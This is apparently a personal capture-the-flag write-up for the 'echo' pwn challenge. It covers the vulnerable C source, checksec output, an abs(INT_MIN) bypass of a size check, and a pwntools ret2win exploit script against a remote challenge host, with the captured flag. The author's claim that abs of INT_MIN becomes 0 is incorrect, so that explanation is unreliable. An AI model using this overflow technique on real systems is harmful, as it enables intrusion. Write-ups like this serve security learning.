# echo

hi, if someone from cryptonite actually reads these, send a hi on 9958810899 otherwise im just going to start putting lorem ipsum

anyways heres the challenge

# challenge

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

#define BUF_SIZE 0x100

/* Call this function! */
void win() {
  char *args[] = {"/bin/cat", "/flag.txt", NULL};
  execve(args[0], args, NULL);
  exit(1);
}

int get_size() {
  // Input size
  int size = 0;
  scanf("%d%*c", &size);

  // Validate size
  if ((size = abs(size)) > BUF_SIZE) {
    puts("[-] Invalid size");
    exit(1);
  }

  return size;
}

void get_data(char *buf, unsigned size) {
  unsigned i;
  char c;

  // Input data until newline
  for (i = 0; i < size; i++) {
    if (fread(&c, 1, 1, stdin) != 1) break;
    if (c == '\n') break;
    buf[i] = c;
  }
  buf[i] = '\0';
}

void echo() {
  int size;
  char buf[BUF_SIZE];

  // Input size
  printf("Size: ");
  size = get_size();

  // Input data
  printf("Data: ");
  get_data(buf, size);

  // Show data
  printf("Received: %s\n", buf);
}

int main() {
  setbuf(stdin, NULL);
  setbuf(stdout, NULL);
  echo();
  return 0;
}
```

right away very easy to see that it's calling some echo function 

- we're inputting the size
- inputting the data aswell into the buffer
- these are both custom made functions
- this is a simple ret2win challenge where the challenge is to overflow off the stack, right into ret address 

```c
[shaurya@omen-arch echo]$ checksec file echo

  _____ _    _ ______ _____ _  __ _____ ______ _____
 / ____| |  | |  ____/ ____| |/ // ____|  ____/ ____|
| |    | |__| | |__ | |    | ' /| (___ | |__ | |
| |    |  __  |  __|| |    |  <  \___ \|  __|| |
| |____| |  | | |___| |____| . \ ____) | |___| |____
 \_____|_|  |_|______\_____|_|\_\_____/|______\_____|

RELRO          Stack Canary     CFI          NX          PIE           RPATH     RUNPATH     Symbols     SafeStack           Stack Clash  W^X Seg  Selfrando     Sanitizers  FORTIFY Lvl  GLIBCXX Assert  FORTIFY  Fortified  Fortifiable  Name
Partial RELRO  No Canary Found  SHSTK & IBT  NX enabled  PIE Disabled  No RPATH  No RUNPATH  45 symbols  No SafeStack Found  No Probes    Enabled  No Selfrando  None        Unknown      Unknown         No       0          1            echo
[shaurya@omen-arch echo]$ 
```

what each of these means

- Partial RELRO - means a whole lot of nothing for now we don't need it to do this one
- No canary found - good for a stack overflow approach
- NX is enabled - but unrequired for our approach, we aren't dropping shellcode
- PIE disabled - no headache of leaking nibbles

```
[shaurya@omen-arch echo]$ file echo
echo: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=8ba77f67086a988184093fcca44fab09c7c87981, for GNU/Linux 3.2.0, not stripped
```

alright its 64 bit

```c
  // Validate size
  if ((size = abs(size)) > BUF_SIZE) {
    puts("[-] Invalid size");
    exit(1);
  }
```

so the thing is we're actually validating sizes, which means pulling off a BOF is impossible unless

notice the condition does size = abs(size), that means negative sizes are treated the same as positive ones

now abs() is known for one overflow bug - if you send in a relatively large negative number, say the integer limit - 

```py
p.sendlineafter(b'Size: ', b'-2147483648')
```

# solution 

this sets the value to 0

why does this happen?

its because the range of integers is -2,147,483,648 to 2,147,483,647

why the extra negative number? why is the range asymmetric?

it's because of two's complement, or essentially the representation of zero is counted as a positive integer

so there's one negative integer added to make the whole thing symmetric

but as soon as you do abs(size) of -2,147,483,648 it tries to become 2,147,483,648

but uh oh 2,147,483,648 representation doesn't exist, so it rounds around to being 0 instead, because of how abs sets the sign bit

```py
from pwn import *

elf = ELF('echo/echo')
p = remote('34.170.146.252', 63155)

win_addr = elf.symbols['win']
log.info(f"win() at {hex(win_addr)}")

p.sendlineafter(b'Size: ', b'-2147483648') 

payload = b'A' * 280 + p64(win_addr)
p.sendlineafter(b'Data: ', payload)

p.interactive()
```

```
[*] Switching to interactive mode
Received: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\xf6\x11@
Alpaca{s1Gn3d_4Nd_uNs1gn3d_s1zEs_c4n_cAu5e_s3ri0us_buGz}
```

i spent a little time in the disassembly figuring out the stack frame since it reserved 272 bytes instead of 260, happens sometimes
